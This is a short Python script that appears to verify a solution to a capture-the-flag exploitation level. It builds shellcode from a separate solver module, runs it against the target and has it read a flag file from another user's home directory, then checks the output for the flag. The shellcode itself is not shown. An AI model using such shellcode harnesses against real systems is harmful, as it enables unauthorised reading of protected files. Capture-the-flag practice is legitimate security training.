#!/usr/bin/env python3
import os
import re
import time

import solve_level5_int80_mmap as solver

NONCE = os.environ.get("VERIFY_NONCE", f"verify-level5-{int(time.time())}")
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def main():
    sc = solver.build_payload()
    out = solver.base.run_shellcode(sc, post_send=b"/home/level5/level5.flag\x00\n")
    m = FLAG_RE.search(out)
    print(out.decode("latin-1", errors="replace"))
    if not m:
        raise SystemExit("VERIFY_FAIL no flag")
    print(f"VERIFY_NONCE:{NONCE}")
    print(f"VERIFY_FLAG:{m.group(0).decode()}")


if __name__ == "__main__":
    main()
